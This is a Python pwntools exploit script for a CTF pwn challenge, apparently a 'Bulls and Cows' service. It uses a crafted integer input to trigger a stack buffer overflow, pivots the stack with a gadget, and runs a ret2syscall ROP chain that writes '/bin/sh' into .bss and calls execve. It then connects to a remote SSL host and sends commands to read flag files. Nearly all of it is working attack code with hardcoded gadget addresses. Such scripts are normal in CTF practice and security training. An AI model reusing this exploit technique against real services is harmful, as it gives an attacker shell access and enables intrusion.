#!/usr/bin/env python3
"""
PWN13 exploit — static-linked x86-64, PIE off, NX on, no canary, partial RELRO.

Vuln: playgame() scanf("%d%d%d") -> n0x310 = a+b+c+864 (unsigned, must be 1..0x310).
      malloc(n0x310) -> read(0, buf, n0x310) -> xx(buf, n0x310) does
      memcpy(stack[768], buf, n0x310).  With n0x310=0x310=784 we overflow exactly
      saved rbp + return address (16 bytes).

Exploit: ret2syscall.  rip = "sub rsp,0x300;ret" (0x4009b9) pivots rsp back into the
      stack buffer (16 bytes in), so our full ROP chain already sitting on the stack
      executes.  read(0,.bss,8) writes "/bin/sh", then execve("/bin/sh",0,0).
"""
from pwn import *

context(arch='amd64', os='linux', log_level='info')

# --- target ---
HOST = 'CHANGE_ME'   # e.g. <sub>.env.ctf2.wetolink.com
PORT = 9997          # CTF2/wetolink remote uses SSL

# --- gadgets (PIE off, base 0x400000, static, not stripped) ---
SUB_RSP_300_RET = 0x4009b9   # sub rsp, 0x300 ; ret
POP_RAX_RET     = 0x41f854   # pop rax ; ret
POP_RDI_RET     = 0x401756   # pop rdi ; ret
POP_RSI_RET     = 0x401877   # pop rsi ; ret
POP_RDX_RET     = 0x442d06   # pop rdx ; ret
SYSCALL_RET     = 0x46f7b5   # syscall ; ret
BSS             = 0x6cc000   # writable .bss for "/bin/sh"

# overflow geometry
BUFSZ       = 768    # xx() local buffer
OVERFLOW    = 16     # saved rbp (8) + ret addr (8)
PIVOT_SKIP  = 16     # bytes of buffer skipped by "sub rsp,0x300;ret"
N0X310      = 784    # 0x310, max memcpy size

def build_payload():
    rop = b''
    rop += b'A' * PIVOT_SKIP
    # stage 1: read(0, BSS, 8) -> "/bin/sh\x00"
    rop += p64(POP_RAX_RET) + p64(0)       # SYS_read
    rop += p64(POP_RDI_RET) + p64(0)       # fd
    rop += p64(POP_RSI_RET) + p64(BSS)     # buf
    rop += p64(POP_RDX_RET) + p64(8)       # len
    rop += p64(SYSCALL_RET)
    # stage 2: execve("/bin/sh", NULL, NULL)
    rop += p64(POP_RAX_RET) + p64(59)      # SYS_execve
    rop += p64(POP_RDI_RET) + p64(BSS)
    rop += p64(POP_RSI_RET) + p64(0)
    rop += p64(POP_RDX_RET) + p64(0)
    rop += p64(SYSCALL_RET)

    payload  = rop.ljust(BUFSZ, b'B')      # fill 768-byte stack buffer
    payload += p64(0)                       # saved rbp (unused)
    payload += p64(SUB_RSP_300_RET)         # ret addr -> pivot
    assert len(payload) == N0X310
    return payload

def exploit(io):
    io.recvuntil(b'Bulls and Cows: ')
    io.sendline(b'0 0 -80')                # 0+0+(-80)+864 = 784 = 0x310
    io.recvuntil(b'You are very smart! input data: ')
    # one shot: payload (784B) + "/bin/sh\0" (8B) for the ROP's read()
    io.send(build_payload() + b'/bin/sh\x00')

def main():
    io = remote(HOST, PORT, ssl=True, sni=HOST)
    exploit(io)
    io.sendline(b'id; cat /flag; cat /flag.txt; cat flag; cat flag.txt; env | grep -i flag')
    io.interactive()

if __name__ == '__main__':
    main()
